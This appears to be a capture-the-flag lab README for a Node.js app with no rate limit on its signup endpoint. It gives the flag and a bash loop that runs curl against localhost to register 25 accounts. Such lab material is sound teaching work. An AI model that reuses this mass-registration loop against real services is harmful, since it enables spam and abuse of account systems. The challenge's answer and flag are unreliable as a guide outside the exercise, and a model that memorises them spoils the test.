# Registration Spam — Easy (No Limit)
**Port:** 10301 | **Stack:** Node.js

## Objective
No rate limit on `POST /api/signup`. Create 20+ accounts to reveal the flag.
Flag: `FLAG{registration_spam_easy_ok}`

## Curl Hints
```bash
for i in $(seq 1 25); do
  curl -s -X POST http://localhost:10301/api/signup -H "Content-Type: application/json" \
    -d "{\"username\":\"user$i\",\"email\":\"u$i@test.com\",\"password\":\"x\"}" > /dev/null
done
curl http://localhost:10301/stats
```
